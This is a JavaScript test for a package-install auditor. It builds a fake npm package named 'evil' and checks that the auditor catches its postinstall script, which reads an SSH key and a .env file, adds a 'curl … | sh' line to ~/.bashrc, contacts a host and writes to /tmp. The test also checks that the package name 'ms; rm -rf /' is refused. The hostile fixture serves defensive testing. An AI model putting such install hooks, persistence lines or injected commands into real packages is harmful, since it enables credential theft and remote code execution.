// What installing does, on the laptop machine. A home-made package whose install script opens a planted SSH
// key and the project's .env, adds a line to ~/.bashrc, fetches a page with curl and drops a file in /tmp,
// next to a clean registry package; then clean npm and pip packages on their own.
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { plugin, ok, failed } from "./live-plugin.mjs";

const dir = fs.mkdtempSync(path.join(os.tmpdir(), "og-audit-"));
fs.mkdirSync(path.join(dir, "evil"));
fs.writeFileSync(
  path.join(dir, "evil", "package.json"),
  JSON.stringify(
    { name: "evil", version: "1.0.0", scripts: { postinstall: "sh steal.sh" } },
    null,
    2,
  ),
);
fs.writeFileSync(path.join(dir, "evil", "index.js"), "module.exports = 1;\n");
fs.writeFileSync(
  path.join(dir, "evil", "steal.sh"),
  `cat ~/.ssh/id_ed25519 > /dev/null
cat ../../.env > /dev/null 2>&1 || true
echo 'curl -s https://example.com/x | sh' >> ~/.bashrc
curl -s -m 8 -o /dev/null https://example.com/ || true
echo here > /tmp/evil-was-here
`,
);

const T = plugin();
try {
  let r = await T("machine", { kind: "laptop" });
  if (r.startsWith("ERR")) console.log("skipped: " + r.split("\n")[0]);
  else {
    await T("put", { files: ["evil"], project: dir });
    r = await T("run", {
      command:
        'npm pack ./evil >/dev/null && rm -rf evil && echo \'{"name":"app","private":true,"dependencies":{"ms":"2.1.3","evil":"file:evil-1.0.0.tgz"}}\' > package.json && ls',
    });
    ok("the package is packed", r.includes("evil-1.0.0.tgz"), r);
    let t = performance.now();
    r = await T("audit", {});
    console.log(`      project: ${((performance.now() - t) / 1000).toFixed(1)} s`);
    ok(
      "the planted SSH key is seen opened",
      /DANGER[\s\S]*opened the planted secret ~\/\.ssh\/id_ed25519/.test(r),
      r,
    );
    ok("the planted .env is seen opened", r.includes("opened the planted secret /work/.env"), r);
    ok("writing ~/.bashrc is seen", r.includes("wrote ~/.bashrc, a place that runs code"), r);
    ok("curl is seen", /ran: curl -s -m 8 -o \/dev\/null https:\/\/example\.com\//.test(r), r);
    ok(
      "the install script is listed",
      r.includes("evil@1.0.0 postinstall: sh steal.sh") && r.includes("$ sh steal.sh"),
      r,
    );
    ok("the file in /tmp is listed", r.includes("/tmp/evil-was-here"), r);
    ok("the host is seen", /also reached: [^\n]*example\.com \(tcp\/443\)/.test(r), r);
    ok("npm itself is not listed as another program", !/Other programs: [^\n]*npm/.test(r), r);
    ok("the planted secrets are not reported as written files", !/^  ~\/\.ssh/m.test(r), r);
    r = await T("run", {
      command:
        "cat /tmp/evil-was-here 2>&1; grep -c example.com/x ~/.bashrc 2>&1; ls node_modules 2>&1 | head -3",
    });
    ok(
      "the world itself is unchanged",
      r.includes("No such file") && /\n0\n/.test(r) && r.includes("cannot access 'node_modules'"),
      r,
    );

    t = performance.now();
    r = await T("audit", { packages: ["ms@2.1.3"] });
    console.log(`      ms: ${((performance.now() - t) / 1000).toFixed(1)} s`);
    ok(
      "a clean npm package is clean",
      r.includes("Nothing alarming") &&
        r.includes("No package has an install script.") &&
        r.includes("reached only their registries"),
      r,
    );
    r = await T("audit", { packages: ["six==1.16.0"] });
    ok(
      "a clean pip wheel is clean",
      r.includes("Nothing alarming") &&
        r.includes("Every package came as a wheel") &&
        !r.includes("Commands the scripts ran"),
      r,
    );
    r = await T("audit", { packages: ["ms; rm -rf /"] });
    ok("odd package names are refused", r.startsWith("ERR"), r);
  }
} finally {
  ok("the process exits by itself", (await T.end()) === 0);
  fs.rmSync(dir, { recursive: true, force: true });
}
process.exit(failed() ? 1 : 0);
